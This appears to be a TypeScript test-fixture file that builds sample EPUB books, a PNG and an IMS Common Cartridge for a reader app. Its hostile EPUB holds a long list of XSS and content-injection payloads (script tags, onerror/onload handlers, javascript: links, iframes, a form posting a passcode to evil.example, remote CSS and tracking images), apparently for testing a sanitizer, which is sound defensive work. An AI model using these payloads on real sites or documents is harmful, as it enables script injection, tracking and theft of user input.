/** Small learning files written for tests: an honest EPUB, a hostile one, and a cartridge. */
import { deflateSync, crc32 } from 'node:zlib';
import type { ZipInput } from './zip';

export function png(width = 240, height = 120, claim?: [number, number]): Uint8Array {
  const chunk = (type: string, data: Buffer) => {
    const body = Buffer.concat([Buffer.from(type), data]);
    const out = Buffer.alloc(body.length + 8);
    out.writeUInt32BE(data.length, 0);
    body.copy(out, 4);
    out.writeUInt32BE(crc32(body), body.length + 4);
    return out;
  };
  const head = Buffer.alloc(13);
  head.writeUInt32BE(claim?.[0] ?? width, 0);
  head.writeUInt32BE(claim?.[1] ?? height, 4);
  head.set([8, 2, 0, 0, 0], 8);
  const row = Buffer.alloc(1 + width * 3, 0x9a);
  row[0] = 0;
  const pixels = Buffer.concat(Array.from({ length: height }, () => row));
  return new Uint8Array(Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 13, 10, 26, 10]), chunk('IHDR', head), chunk('IDAT', deflateSync(pixels)), chunk('IEND', Buffer.alloc(0))]));
}

const container = '<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/book.opf" media-type="application/oebps-package+xml"/></rootfiles></container>';
const xhtml = (title: string, body: string) =>
  `<?xml version="1.0" encoding="utf-8"?><html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops"><head><title>${title}</title></head><body>${body}</body></html>`;

export interface EpubInput {
  pages: { file: string; title: string; body: string }[];
  metadata?: string;
  extra?: ZipInput[];
}
export function epub({ pages, metadata, extra = [] }: EpubInput): ZipInput[] {
  const items = pages.map((p, i) => `<item id="c${i}" href="${p.file}" media-type="application/xhtml+xml"/>`).join('');
  return [
    { name: 'mimetype', data: 'application/epub+zip', store: true },
    { name: 'META-INF/container.xml', data: container },
    {
      name: 'OEBPS/book.opf',
      data: `<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/">${metadata ?? '<dc:title>Test book</dc:title>'}</metadata><manifest><item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>${items}</manifest><spine>${pages.map((_, i) => `<itemref idref="c${i}"/>`).join('')}</spine></package>`,
    },
    { name: 'OEBPS/nav.xhtml', data: xhtml('Contents', `<nav epub:type="toc"><ol>${pages.map((p) => `<li><a href="${p.file}">${p.title}</a></li>`).join('')}</ol></nav>`) },
    ...pages.map((p) => ({ name: `OEBPS/${p.file}`, data: xhtml(p.title, p.body) })),
    ...extra,
  ];
}

const filler = Array.from({ length: 30 }, (_, i) => `<p id="para${i}">Paragraph ${i + 1}. Water the seedlings in the early morning, when the soil is cool and the leaves have time to dry before night.</p>`).join('');

export const honestBook = epub({
  metadata: '<dc:title>Growing vegetables at home</dc:title><dc:creator>Test Writer</dc:creator><dc:publisher>LifeLink tests</dc:publisher><dc:language>en</dc:language><dc:rights>Made for testing. CC BY 4.0, https://creativecommons.org/licenses/by/4.0/</dc:rights>',
  pages: [
    { file: 'one.xhtml', title: 'Choosing a place', body: '<h1>Choosing a place</h1><p>Most vegetables need <strong>six hours of sun</strong>.<a id="empty"/> See <a href="two.xhtml#para20">watering</a>.</p><p><img src="img/sun.png" alt="A sunny garden bed"/></p><h2>What to look for</h2><ul><li>Sun</li><li>Shelter from wind</li><li>Water nearby</li></ul><table><tr><th>Plant</th><th>Sun</th></tr><tr><td>Tomato</td><td>8 hours</td></tr><tr><td>Lettuce</td><td>4 hours</td></tr></table><p>Read more at <a href="https://garden.example/guide">the garden guide</a>.</p>' },
    { file: 'two.xhtml', title: 'Watering', body: `<h1>Watering</h1>${filler}` },
  ],
  extra: [{ name: 'OEBPS/img/sun.png', data: png() }],
});

/** Every trick we could think of. Each would set window.pwned or contact evil.example if it worked. */
export const hostileBody = `<h1 onclick="window.pwned=1">Hello</h1>
<script>window.pwned=1</script><script src="https://evil.example/x.js"></script>
<img src="x" onerror="window.pwned=1" alt="missing"/><img src="https://evil.example/track.png" alt="remote"/>
<img srcset="https://evil.example/a.png 1x" src="data:image/svg+xml,&lt;svg onload='window.pwned=1'/&gt;" alt=""/>
<svg onload="window.pwned=1"><script>window.pwned=1</script><image href="https://evil.example/s.png"/><a href="javascript:window.pwned=1"><text>x</text></a></svg>
<math><mtext><style>&lt;img src=x onerror=window.pwned=1&gt;</style></mtext></math>
<iframe src="https://evil.example/"></iframe><object data="https://evil.example/o"></object><embed src="https://evil.example/e"/>
<video src="https://evil.example/v" autoplay=""></video><audio src="https://evil.example/a" autoplay=""></audio>
<form action="https://evil.example/post" method="post"><p>Inside the form</p><input name="passcode" value="1"/><button>Send</button></form>
<a href="javascript:window.pwned=1">js</a> <a href="JaVaScRiPt&#58;window.pwned=1">js2</a> <a href="data:text/html,hi">data</a>
<a href="#/me/settings">inside</a> <a href="../../../../me/settings">up</a> <a href="//evil.example/p">slashes</a> <a href="https://evil.example/ok" target="_top" ping="https://evil.example/ping">outside</a>
<p style="background:url(https://evil.example/bg.png);position:fixed;inset:0" class="shell__sos" id="root">Styled</p>
<base href="https://evil.example/"/><link rel="stylesheet" href="https://evil.example/c.css"/><meta http-equiv="refresh" content="0;url=https://evil.example/"/>
<style>@import url(https://evil.example/i.css); body{display:none}</style>
<p data-picture="0" data-from="https://evil.example/d.png">Data attributes</p><div background="https://evil.example/b.png">Last words</div>`;

export const hostileBook = epub({
  metadata: '<dc:title>&lt;img src=x onerror=window.pwned=1&gt;</dc:title><dc:creator>&lt;script&gt;window.pwned=1&lt;/script&gt;</dc:creator>',
  pages: [{ file: 'evil.xhtml', title: 'Page &lt;b onmouseover=window.pwned=1&gt;', body: hostileBody }],
});

export const cartridge: ZipInput[] = [
  {
    name: 'imsmanifest.xml',
    data: `<?xml version="1.0"?><manifest identifier="m" xmlns="http://www.imsglobal.org/xsd/imsccv1p1/imscp_v1p1" xmlns:lomimscc="http://ltsc.ieee.org/xsd/imsccv1p1/LOM/manifest">
<metadata><schema>IMS Common Cartridge</schema><schemaversion>1.1.0</schemaversion><lomimscc:lom><lomimscc:general><lomimscc:title><lomimscc:string>Fractions for cooking</lomimscc:string></lomimscc:title></lomimscc:general><lomimscc:rights><lomimscc:description><lomimscc:string>https://creativecommons.org/licenses/by-nc-sa/4.0/</lomimscc:string></lomimscc:description></lomimscc:rights></lomimscc:lom></metadata>
<organizations><organization identifier="o" structure="rooted-hierarchy"><item identifier="root"><item identifier="i2" identifierref="r2"><title>Halves and quarters</title></item><item identifier="i1" identifierref="r1"><title>Cups and spoons</title></item><item identifier="i3" identifierref="r3"><title>Quiz</title></item></item></organization></organizations>
<resources><resource identifier="r1" type="webcontent" href="a.html"><file href="a.html"/></resource><resource identifier="r2" type="webcontent" href="b.html"><file href="b.html"/></resource><resource identifier="r3" type="imsqti_xmlv1p2/imscc_xmlv1p1/assessment"><file href="quiz.xml"/></resource></resources></manifest>`,
  },
  { name: 'a.html', data: '<!doctype html><title>A</title><p>A cup holds sixteen spoons.' },
  { name: 'b.html', data: '<!doctype html><title>B</title><p>Two quarters make a half. <a href="a.html">Cups</a>' },
  { name: 'quiz.xml', data: '<questestinterop/>' },
];
